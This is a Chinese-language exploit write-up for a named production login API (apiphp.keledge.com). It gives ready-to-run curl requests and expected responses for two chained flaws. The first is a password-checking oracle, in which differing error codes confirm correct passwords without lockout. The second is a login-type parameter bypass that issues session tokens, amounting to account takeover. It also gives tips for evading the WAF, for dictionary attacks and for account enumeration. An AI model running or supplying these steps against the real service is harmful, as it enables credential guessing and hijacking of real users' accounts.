# apiphp /v1/api/userinfo/login：口令有效性 oracle（Code22 vs Code31）+ type 白名单绕过

## 1. 一句话

`https://apiphp.keledge.com/v1/api/userinfo/login` 有两条独立缺陷叠加：

- **口令有效性 oracle**：口令校验发生在"登录白名单"校验之前。因此对任意账号提交 `type=1` 时，
  **错误口令 → Code31「用户名或密码错误」**，**正确口令 → Code22「您不属于允许登录的用户范畴」**。
  攻击者无需登录成功，就能把任意账号的口令字典跑成"是/否"，且没有验证码、没有签名、没有失败锁定。
- **type 白名单绕过**：白名单门只挂在 `type=1`（和 `type=2`），`type=3`~`type=63` 走其它登录分支，
  不再复核该白名单。于是"口令正确但不在白名单"的账号，改 `type=3` 就直接 `Code:200 登录成功`
  并签发 `AccessToken` / `RefreshToken`，即账号接管。

两者串起来即：**先用 oracle 免费验证口令 → 再用 type 绕过白名单把口令换成真实会话**。

## 2. 前置条件

- 目标 `https://apiphp.keledge.com` 可达，无需任何登录态 / Cookie / AccessToken / 签名参数。
- `Content-Type: application/x-www-form-urlencoded`。
- 必带两个公共参数（缺了会报 Code14）：
  - `deviceToken=<UUID 形式设备号>`，任意值即可，如 `11111111-1111-1111-1111-111111111111`；
  - `AppId=1`（实测 1 / 6 / 7 / 12 / 63 均可通过，不影响账号体系）。
- 已知一个待测账号（手机号或登录名）。账号存在性可先用 `/v1/api/sms/create` 侧信道枚举。

## 3. 三步验证（每步都要有回显，缺一步都不算数）

### 步骤 A：阴性对照 —— 错误口令 + type=1

```bash
curl -sk -X POST 'https://apiphp.keledge.com/v1/api/userinfo/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'account=<手机号或登录名>&password=<错误口令>&type=1&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1'
```

```json
{"Success":false,"Code":31,"Description":"用户名或密码错误","Data":null}
```

### 步骤 B：口令有效性 oracle —— 正确口令 + type=1

```bash
curl -sk -X POST 'https://apiphp.keledge.com/v1/api/userinfo/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'account=<手机号或登录名>&password=<候选口令>&type=1&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1'
```

```json
{"Success":false,"Code":22,"Description":"您不属于允许登录的用户范畴","Data":null}
```

**判据：Code22 ≠ Code31 即证明"账号存在 + 口令正确"，只是被白名单门拦下。**
这是本漏洞最关键的一步 —— 不需要成功登录就能确认口令。

### 步骤 C：type 绕过白名单 → 拿到会话

```bash
curl -sk -X POST 'https://apiphp.keledge.com/v1/api/userinfo/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'account=<手机号或登录名>&password=<已确认正确的口令>&type=3&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1'
```

```json
{"Success":true,"Code":200,"Description":"登录成功",
 "Data":{"Id":<UserId>,"NickName":"<昵称>","MobileNumber":"<手机号>","UserType":3,
   "ExtendData":{"AccessToken":"<token>","AccessTokenExpirationTime":"<ts>",
                 "RefreshToken":"<rt>","IsSuperAdmin":false,"OrganizationId":<orgId>}}}
```

**判据：`Code:200` 且 `Data.ExtendData.AccessToken` 非空。** `type=4/5/6/7/8/9/10/12/63`
同样成功且返回同一 token（token 按账号签发，与 type 无关）。`type=3` 分支仍会校验口令，
所以必须先用步骤 B 确认口令，否则拿到的还是 Code31。

### 步骤 D（可选）：坐实会话

```bash
curl -sk 'https://apiphp.keledge.com/v1/api/userinfo/detail?accessToken=<token>&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1'
```

返回自身档案即证明 token 有效（不是伪造/回显巧合）。

## 4. 判据表

| 观测 | 含义 |
|---|---|
| `Code:31 用户名或密码错误` | 账号不存在 或 口令错误（不可区分） |
| `Code:22 您不属于允许登录的用户范畴` | **账号存在 + 口令正确**，仅被 type=1 白名单门拦截 → oracle 命中 |
| `Code:200 登录成功` + AccessToken | type 分支绕过成功，账号接管完成 |
| `Code:14 缺少参数:DeviceToken / AppId` | 补公共参数，不是认证失败 |
| `Code:35 您无权访问` | 会话有效但该账号无此接口权限（属正常，换 userinfo/detail 之类做证据） |
| `Code:31` 在 type=3 下 | type=3 也校验口令，说明口令还没对 —— 回步骤 B 继续跑字典 |

## 5. 影响

- 任意账号口令可被**离线字典 + 在线 oracle**批量确认，且接口无验证码、无锁定、无频率限制；
- 读者账号（UserType=3）即使不在后台白名单，也能凭口令直接换到可用会话；
- 会话可用于后续所有 apiphp 接口（个人信息、日志、组织信息等），构成账号接管；
- 与"后台管理员 type=1 弱口令"链路叠加时，先 oracle 筛口令再定向打，命中率显著提高。

## 6. 失败常见原因

1. **一直 Code31** —— 账号格式不对：手机号传 11 位纯数字，登录名传 `log/list` 里的 `UserName`
   （不是 Id）；或口令确实错。
2. **一直 Code22 且换 type 也不通** —— 该账号口令错（Code22 只在口令正确时出现），
   说明命中的是另一种前置分支；换账号或确认口令来源。
3. **Code14 缺参数** —— `deviceToken` 必须是 UUID 形式字符串，`AppId` 必带。
4. **请求被 WAF/代理拦截出现 403/HTML** —— 直连时禁本地代理（`--noproxy '*'`）或用 `--resolve`
   固定 IP；`Content-Type` 必须是 `application/x-www-form-urlencoded`，不要发 JSON。
5. **type=1 成功但 UserType 不是预期** —— type=1 是管理员通道，普通账号在这里会被白名单挡回 Code22，
   这属于正常现象，改用 type=3。

## 7. 与既有条目的区别（防重复）

- `keledge-gateway-userinfo-login-type-whitelist-bypass-crossap`：打的是 **gateway.keledge.com/transfer**
  的 kezhi_admin（AppId=6）网关分支，**需要离线伪造 SHA-1 签名 + device/bind**，目的是拿后台登录态。
  本条打的是 **apiphp.keledge.com 直连**，**无签名、无 bind、无 AppId 限制**，且核心是 **Code22 口令 oracle**。
- `admin.keledge.com-后台管理员弱凭据接管-...`：讲的是"日志泄露登录名 + 昵称+123456 弱口令"的**口令来源**。
  本条讲的是**怎么不登录就确认任意口令**，可作为那条链路的前置筛选器。